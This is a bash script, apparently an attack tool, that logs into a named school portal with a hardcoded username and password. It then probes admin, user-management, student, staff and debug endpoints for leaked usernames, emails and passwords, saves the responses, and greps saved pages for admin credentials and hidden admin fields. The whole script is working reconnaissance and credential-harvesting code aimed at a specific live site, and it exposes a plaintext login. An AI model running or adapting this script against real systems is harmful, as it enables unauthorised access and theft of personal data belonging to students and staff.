#!/bin/bash
# Search for password information in authenticated areas

BASE_URL="https://portal.cloudcampus24.com"
COOKIE_FILE="/tmp/cloudcampus_auth_cookies.txt"

GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

echo "================================================================================"
printf "${CYAN}Searching for Password Information Leaks${NC}\n"
echo "================================================================================"
echo ""

# Re-login to ensure fresh session
printf "${YELLOW}[*] Re-establishing authenticated session...${NC}\n"
csrf=$(curl -s -k --cookie-jar "$COOKIE_FILE" "${BASE_URL}/UserAuth/Login" | grep -o '__RequestVerificationToken.*value="[^"]*"' | grep -o 'value="[^"]*"' | cut -d'"' -f2)

curl -s -k -L \
    -X POST \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "UserName=DHA570292@dcc&Password=Byazid129&__RequestVerificationToken=${csrf}" \
    --cookie-jar "$COOKIE_FILE" \
    --cookie "$COOKIE_FILE" \
    "${BASE_URL}/UserAuth/Login" > /dev/null

printf "${GREEN}[+] Session established${NC}\n\n"

# Try to access various API endpoints that might leak information
api_tests=(
    "/api/v1/user"
    "/api/v1/users"
    "/api/v1/auth"
    "/api/v1/admin"
    "/api/user/list"
    "/api/users/all"
    "/api/account"
    "/api/accounts"
    "/Administration/Users"
    "/Admin/Users/List"
    "/Admin/User"
    "/Admin/GetUsers"
    "/User/GetAll"
    "/UserManagement"
    "/UserManagement/List"
    "/UserManagement/GetUsers"
)

printf "${YELLOW}[*] Testing API endpoints for user information...${NC}\n\n"

for api in "${api_tests[@]}"; do
    response=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}${api}")
    
    # Check if response contains user/admin information
    if echo "$response" | grep -Eqi "admin|username|email|password" && ! echo "$response" | grep -qi "not found\|404\|error"; then
        printf "${GREEN}[+] Found data at: ${api}${NC}\n"
        echo "$response" | head -30
        echo "$response" > "/tmp/api_leak_$(echo $api | tr '/' '_').json"
        echo ""
    fi
done

# Try to get user list via student/staff endpoints
printf "\n${YELLOW}[*] Checking student/staff management endpoints...${NC}\n\n"

student_endpoints=(
    "/Student/GetAll"
    "/Student/List"
    "/Staff/List"
    "/Staff/GetAll"
    "/Teacher/List"
    "/Administration/Staff"
)

for endpoint in "${student_endpoints[@]}"; do
    response=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}${endpoint}")
    
    if echo "$response" | grep -qi "admin\|user\|email" && [ ${#response} -gt 100 ]; then
        printf "${GREEN}[+] Found data at: ${endpoint}${NC}\n"
        echo "$response" | head -20
        echo ""
    fi
done

# Check if we can access debug/trace endpoints while authenticated
printf "\n${YELLOW}[*] Testing debug endpoints...${NC}\n\n"

debug_endpoints=(
    "/trace.axd"
    "/elmah.axd"
    "/.well-known/security.txt"
    "/debug"
    "/api/debug"
)

for endpoint in "${debug_endpoints[@]}"; do
    response=$(curl -s -k -w "\n%{http_code}" --cookie "$COOKIE_FILE" "${BASE_URL}${endpoint}")
    status=$(echo "$response" | tail -1)
    
    if [ "$status" = "200" ]; then
        printf "${GREEN}[+] Accessible: ${endpoint}${NC}\n"
        content=$(echo "$response" | head -n -1)
        echo "$content" | head -20
        echo ""
    fi
done

# Search all saved HTML files for password information
printf "\n${YELLOW}[*] Analyzing saved content for password patterns...${NC}\n\n"

grep -rh "password.*admin\|admin.*password\|admin@dcc" /tmp/*.html 2>/dev/null | \
    grep -v "Change Password\|Forgot Password\|Reset Password" | \
    head -10

printf "\n${YELLOW}[*] Searching for JavaScript variables with user data...${NC}\n\n"

grep -rh "var.*admin\|const.*admin\|let.*admin" /tmp/dashboard*.html 2>/dev/null | head -10

printf "\n${YELLOW}[*] Searching for hidden form fields...${NC}\n\n"

grep -rh 'type="hidden".*admin' /tmp/*.html 2>/dev/null | head -10

echo ""
echo "================================================================================"
printf "${CYAN}Search Complete${NC}\n"
echo "================================================================================"
